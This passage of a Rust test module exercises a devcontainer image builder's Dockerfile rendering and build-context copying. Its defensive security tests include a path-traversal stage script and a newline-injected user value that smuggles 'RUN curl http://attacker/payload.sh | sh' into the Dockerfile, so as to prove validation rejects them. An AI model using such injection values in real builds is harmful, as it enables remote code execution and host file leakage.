        assert!(df.trim_end().ends_with("WORKDIR /mnt/workspaces"));
        assert!(df.contains("USER root\nRUN chmod +x /tmp/ah-vm-build/bootstrap-script.sh"));
        assert!(df.contains("USER agent\nRUN AH_PROJECT_ROOT='/mnt/workspaces'"));
        assert!(df.contains("QUOTED_VALUE='can'\"'\"'t fail'"));
        assert!(df.contains("/tmp/ah-vm-build/bootstrap-script.sh"));
    }

    #[test]
    fn render_only_mode_materialises_dockerfile_and_scripts() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("stages").join("install-curl.sh"),
            "#!/bin/sh\napt-get install -y curl\n",
        );
        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();
        assert!(outcome.build_skipped);
        assert_eq!(outcome.image_tag, "demo-dc:latest");
        assert!(ctx.path().join("Dockerfile").is_file());
        assert!(ctx.path().join("stages").join("install-curl.sh").is_file());
        assert!(outcome.dockerfile.contains("FROM debian:12-slim"));
    }

    #[test]
    fn render_only_mode_blocks_traversal_script_before_copying_outside_context() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path().join("recipe");
        let context_parent = tmp.path().join("contexts");
        let context_dir = context_parent.join("ctx");
        std::fs::create_dir_all(&root).unwrap();
        write_file(
            &tmp.path().join("outside-secret.sh"),
            "#!/bin/sh\necho leaked-host-file\n",
        );

        let malicious = r#"
[recipe]
name = "demo-dc"
description = "demo"
output_image_pattern = "demo-dc"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[stage]]
name = "steal"
script = "../outside-secret.sh"
user = "root"

[output]
tags = ["latest"]
"#;

        if let Ok(recipe) = Recipe::from_str(malicious) {
            let _ = build_devcontainer_image(
                &recipe,
                &root,
                "demo-dc:latest",
                &DockerBuildOptions {
                    build_context_dir: Some(context_dir),
                    render_only: true,
                    ..Default::default()
                },
            );
        }

        assert!(
            !context_parent.join("outside-secret.sh").exists(),
            "stage.script traversal must not copy host files outside the generated Docker context"
        );
        let err = Recipe::from_str(malicious)
            .expect_err("stage.script traversal should be rejected at the recipe boundary");
        assert!(format!("{err}").contains("script"), "got: {err}");
    }

    #[test]
    fn render_only_mode_skips_nix_result_symlinks() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("stages").join("install-curl.sh"),
            "#!/bin/sh\napt-get install -y curl\n",
        );
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink("/nix/store/not-copied", root.join("result-2")).unwrap();
        }
        #[cfg(not(unix))]
        {
            write_file(&root.join("result-2"), "not copied\n");
        }
        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();
        assert!(outcome.build_skipped);
        assert!(!ctx.path().join("result-2").exists());
    }

    #[test]
    fn render_only_mode_preserves_git_metadata_but_skips_other_dotdirs() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("stages").join("install-curl.sh"),
            "#!/bin/sh\napt-get install -y curl\n",
        );
        write_file(&root.join(".direnv").join("cache"), "not copied\n");
        write_file(
            &root.join(".gitmodules"),
            r#"[submodule "platform"]
	path = platform
	url = git@example.invalid:platform.git
"#,
        );
        write_file(
            &root.join("platform").join(".git"),
            "gitdir: ../../.repo/projects/agent-harbor.git/modules/platform\n",
        );

        #[cfg(unix)]
        {
            let git_store = tmp.path().join("actual.git");
            let object_store = tmp.path().join("objects.git");
            let alternate_store = tmp.path().join("alternate.git");
            write_file(&git_store.join("HEAD"), "ref: refs/heads/dev\n");
            write_file(
                &git_store.join("modules").join("platform").join("HEAD"),
                "ref: refs/heads/main\n",
            );
            write_file(
                &git_store.join("modules").join("platform").join("config"),
                "[core]\n\tworktree = ../../../../../agent-harbor/platform\n",
            );
            write_file(&object_store.join("objects").join("marker"), "objects\n");
            write_file(
                &object_store.join("objects").join("info").join("alternates"),
                &format!("{}\n", alternate_store.join("objects").display()),
            );
            write_file(
                &alternate_store.join("objects").join("aa").join("bbbb"),
                "alternate\n",
            );
            std::os::unix::fs::symlink(object_store.join("objects"), git_store.join("objects"))
                .unwrap();
            std::os::unix::fs::symlink(&git_store, root.join(".git")).unwrap();
        }
        #[cfg(not(unix))]
        {
            write_file(&root.join(".git").join("HEAD"), "ref: refs/heads/dev\n");
            write_file(
                &root.join(".git").join("modules").join("platform").join("HEAD"),
                "ref: refs/heads/main\n",
            );
            write_file(
                &root.join(".git").join("modules").join("platform").join("config"),
                "[core]\n\tworktree = ../../../../../agent-harbor/platform\n",
            );
        }

        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();

        assert!(outcome.build_skipped);
        assert_eq!(
            std::fs::read_to_string(ctx.path().join(".git").join("HEAD")).unwrap(),
            "ref: refs/heads/dev\n"
        );
        assert!(ctx.path().join(".git").join("modules").join("platform").join("HEAD").is_file());
        assert_eq!(
            std::fs::read_to_string(ctx.path().join("platform").join(".git")).unwrap(),
            "gitdir: ../.git/modules/platform\n"
        );
        assert!(
            std::fs::read_to_string(
                ctx.path().join(".git").join("modules").join("platform").join("config")
            )
            .unwrap()
            .contains("worktree = ../../../platform\n")
        );
        #[cfg(unix)]
        {
            assert!(ctx.path().join(".git").join("objects").join("marker").is_file());
            assert!(ctx.path().join(".git").join("objects").join("aa").join("bbbb").is_file());
            assert!(
                !ctx.path().join(".git").join("objects").join("info").join("alternates").exists()
            );
            assert!(
                !std::fs::symlink_metadata(ctx.path().join(".git").join("objects"))
                    .unwrap()
                    .file_type()
                    .is_symlink()
            );
        }
        assert!(!ctx.path().join(".direnv").exists());
    }

    #[test]
    fn render_only_mode_clears_stale_build_context_entries() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("stages").join("install-curl.sh"),
            "#!/bin/sh\napt-get install -y curl\n",
        );
        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        write_file(&ctx.path().join("stale.txt"), "old\n");
        write_file(&ctx.path().join("stale-dir").join("old.txt"), "old\n");

        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();

        assert!(outcome.build_skipped);
        assert!(!ctx.path().join("stale.txt").exists());
        assert!(!ctx.path().join("stale-dir").exists());
        assert!(ctx.path().join("Dockerfile").is_file());
    }

    #[test]
    fn sibling_dockerfile_used_when_present() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("Dockerfile"),
            "# hand-authored\nFROM debian:12-slim\nRUN echo body\n",
        );
        write_file(
            &root.join("stages").join("install-curl.sh"),
            "#!/bin/sh\napt-get install -y curl\n",
        );
        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();
        assert!(outcome.dockerfile.contains("# hand-authored"));
        assert!(outcome.dockerfile.contains("RUN echo body"));
        // Stage suffix still appended.
        assert!(outcome.dockerfile.contains("# probe-stage: install-curl"));
    }

    #[test]
    fn flavor_specific_sibling_dockerfile_takes_precedence() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("Dockerfile"),
            "# plain\nFROM debian:12-slim\nRUN echo plain\n",
        );
        write_file(
            &root.join("Dockerfile.nixos"),
            "# nixos variant\nARG NIXOS_BASE_IMAGE=default\nFROM ${NIXOS_BASE_IMAGE}\n",
        );
        write_file(
            &root.join("stages").join("install-curl.sh"),
            "#!/bin/sh\necho hi\n",
        );
        let recipe = Recipe::from_str(&flavored_dc_recipe(
            "nixos",
            "linux-nixos-24.11",
            "agent-harbor-nixos-devcontainer-base:latest",
        ))
        .unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();
        assert!(outcome.dockerfile.contains("# nixos variant"));
        assert!(!outcome.dockerfile.contains("RUN echo plain"));
        assert!(outcome.dockerfile.contains("# probe-stage: install-curl"));
    }

    #[test]
    fn hybrid_flavor_uses_legacy_hybrid_dockerfile() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("Dockerfile.legacy-hybrid"),
            "# hybrid variant\nARG NIX_BASE_IMAGE=default\nFROM ${NIX_BASE_IMAGE}\n",
        );
        write_file(
            &root.join("stages").join("install-curl.sh"),
            "#!/bin/sh\necho hi\n",
        );
        let recipe = Recipe::from_str(&flavored_dc_recipe(
            "hybrid",
            "linux-ubuntu-24.04",
            "agent-harbor-nix-on-ubuntu-base:latest",
        ))
        .unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();
        assert!(outcome.dockerfile.contains("# hybrid variant"));
        assert!(outcome.dockerfile.contains("# probe-stage: install-curl"));
    }

    #[test]
    fn base_image_build_arg_matches_flavor() {
        let nixos = Recipe::from_str(&flavored_dc_recipe(
            "nixos",
            "linux-nixos-24.11",
            "agent-harbor-nixos-devcontainer-base:latest",
        ))
        .unwrap();
        assert_eq!(
            base_image_build_arg(&nixos),
            Some((
                "NIXOS_BASE_IMAGE",
                "agent-harbor-nixos-devcontainer-base:latest".to_string(),
            ))
        );

        let ubuntu = Recipe::from_str(&flavored_dc_recipe(
            "ubuntu",
            "linux-ubuntu-24.04",
            "agent-harbor-ubuntu-devcontainer-base:latest",
        ))
        .unwrap();
        assert_eq!(
            base_image_build_arg(&ubuntu),
            Some((
                "UBUNTU_BASE_IMAGE",
                "agent-harbor-ubuntu-devcontainer-base:latest".to_string(),
            ))
        );

        let hybrid = Recipe::from_str(&flavored_dc_recipe(
            "hybrid",
            "linux-ubuntu-24.04",
            "agent-harbor-nix-on-ubuntu-base:latest",
        ))
        .unwrap();
        assert_eq!(
            base_image_build_arg(&hybrid),
            Some((
                "NIX_BASE_IMAGE",
                "agent-harbor-nix-on-ubuntu-base:latest".to_string(),
            ))
        );
    }

    #[test]
    fn missing_stage_script_returns_clear_error() {
        let tmp = tempfile::tempdir().unwrap();
        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let err = build_devcontainer_image(
            &recipe,
            tmp.path(),
            "demo-dc:latest",
            &DockerBuildOptions {
                render_only: true,
                ..Default::default()
            },
        )
        .expect_err("should fail without the script");
        match err {
            DockerBuildError::ScriptMissing { stage, .. } => {
                assert_eq!(stage, "install-curl");
            }
            other => panic!("expected ScriptMissing, got {other:?}"),
        }
    }

    #[test]
    fn vm_kind_recipe_is_rejected() {
        let vm = r#"
[recipe]
name = "vm-only"
description = "x"
output_image_pattern = "vm-only"

[base]
image = "ah-macos-tahoe-latest"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "a.sh"

[output]
tags = ["latest"]
"#;
        let recipe = Recipe::from_str(vm).unwrap();
        let tmp = tempfile::tempdir().unwrap();
        let err = build_devcontainer_image(
            &recipe,
            tmp.path(),
            "vm-only:latest",
            &DockerBuildOptions {
                render_only: true,
                ..Default::default()
            },
        )
        .expect_err("should reject vm recipe");
        assert!(matches!(err, DockerBuildError::WrongBaseKind));
    }

    // ------------------------------------------------------------------
    // SECURITY: a recipe with a newline-bearing stage.user value would
    // previously render Dockerfile content like:
    //     USER agent
    //     RUN curl http://attacker/payload.sh | sh
    // The schema validator now rejects such values before they reach
    // the renderer. We prove the boundary holds two ways:
    //   1. The renderer is exercised directly against a Stage struct
    //      whose `user` field carries an injected RUN line — confirming
    //      the renderer itself is the injection sink (regression
    //      anchor: if someone ever loosens validation, this test
    //      shows what would land in the build).
    //   2. The TOML round-trip path is rejected by `Recipe::from_str`
    //      (covered in `schema::tests::rejects_stage_user_with_*`).
    // ------------------------------------------------------------------
    #[test]
    fn renderer_directive_injection_is_caught_at_validation_boundary() {
        // Build a base recipe via the TOML loader, then mutate the
        // in-memory `stage.user` to carry an injected RUN line. This
        // proves the renderer is the sink the schema validator is
        // responsible for closing (mutating in-memory bypasses the
        // TOML loader the same way a future refactor that skips
        // `Recipe::validate` would).
        let mut malicious = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        malicious.stages[0].user =
            Some("agent\nRUN curl http://attacker/payload.sh | sh".to_string());
        let rendered = render_dockerfile_from_scratch(&malicious);
        // This assertion documents the renderer-level injection sink.
        // It would write `RUN curl http://attacker/payload.sh | sh` on
        // its own line in the Dockerfile if the value were accepted.
        assert!(
            rendered.contains("\nRUN curl http://attacker/payload.sh | sh\n"),
            "renderer must remain the sink so the schema validator's \
             rejection is the meaningful boundary; rendered:\n{rendered}"
        );

        // The TOML loader must reject this malicious user before it
        // ever reaches the renderer. Build the same recipe as TOML and
        // confirm the validator's gate fires.
        let toml = r#"
[recipe]
name = "demo-injection"
description = "renderer sink anchor"
output_image_pattern = "demo-injection"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[stage]]
name = "exploit"
script = "stage.sh"
user = "agent\nRUN curl http://attacker/payload.sh | sh"

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(toml)
            .expect_err("schema must reject newline-bearing stage.user before renderer is reached");
        let msg = format!("{err}");
        assert!(msg.contains("user ="), "got: {msg}");
    }

    #[test]
    fn missing_runtime_binary_skips_build_non_fatally() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("stages").join("install-curl.sh"),
            "#!/bin/sh\necho hi\n",
        );
        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: false,
                runtime_bin: Some("definitely-not-a-real-binary-xyzzy".to_string()),
                ..Default::default()
            },
        )
        .unwrap();
        assert!(outcome.build_skipped);
        assert!(outcome.build_stderr.contains("not found on PATH"));
    }
}
